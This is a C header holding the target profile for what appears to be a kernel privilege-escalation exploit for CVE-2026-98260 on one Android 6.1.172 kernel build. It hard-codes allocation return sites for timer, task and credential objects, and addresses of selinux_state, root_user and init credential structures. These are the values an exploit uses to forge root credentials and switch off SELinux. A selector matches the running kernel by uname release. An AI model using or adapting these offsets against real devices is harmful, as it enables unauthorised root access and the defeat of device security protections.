/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 * Adapted for the boot.img kernel by Shunyung Wang, 2026.
 */

/*
 * CVE-2026-98260 kernel profile for the kernel inside boot.img.
 *
 * Release : 6.1.172-android14-11-g1c369adfa332-ab16037590
 * Source  : boot.img (Android boot image, kernel body at offset 0x1000)
 *
 * Values were derived from that image only:
 *   - kallsyms reconstructed from the image (vmlinux-to-elf / pyelftools)
 *   - timer_site = do_timer_create+0xa4 (bl kmem_cache_alloc), return address
 *   - task_site  = dup_task_struct (bl kmem_cache_alloc_node), return address
 *   - cred_low21 = prepare_creds+0x20 (bl kmem_cache_alloc), return low21
 *   - selinux_state / root_user / init_* = kallsyms link-time VAs
 *
 * The profile is a static adaptation of the boot.img kernel.  It is selected
 * only for the exact uname release, so a different build refuses to run.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
};

/* sizeof(struct k_itimer) on the boot.img kernel (6.1.172). */
#ifndef CVE98260_TIMER_ALLOC
#define CVE98260_TIMER_ALLOC 0x108ULL
#endif

static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.1.172-android14-11-g1c369adfa332-ab16037590",
        "boot.img 6.1.172-android14-11 (static adaptation by Shunyung Wang)",
        0,
        0, 0, 0, 0,
        0xffffffc008192f80ULL, 0x192f80ULL,
        0xffffffc0080aba1cULL, 0x0aba1cULL,
        0x0e4b4cULL,
        0xffffffc00a27c848ULL,
        0xffffffc00a0505c0ULL,
        0xffffffc00a050330ULL,
        0xffffffc00a0518e0ULL,
        0xffffffc00a051e48ULL,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    size_t i;

    if (uname(&u) != 0)
        return NULL;
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++)
        if (!strcmp(u.release, cve98260_profiles[i].release))
            return &cve98260_profiles[i];
    return NULL;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
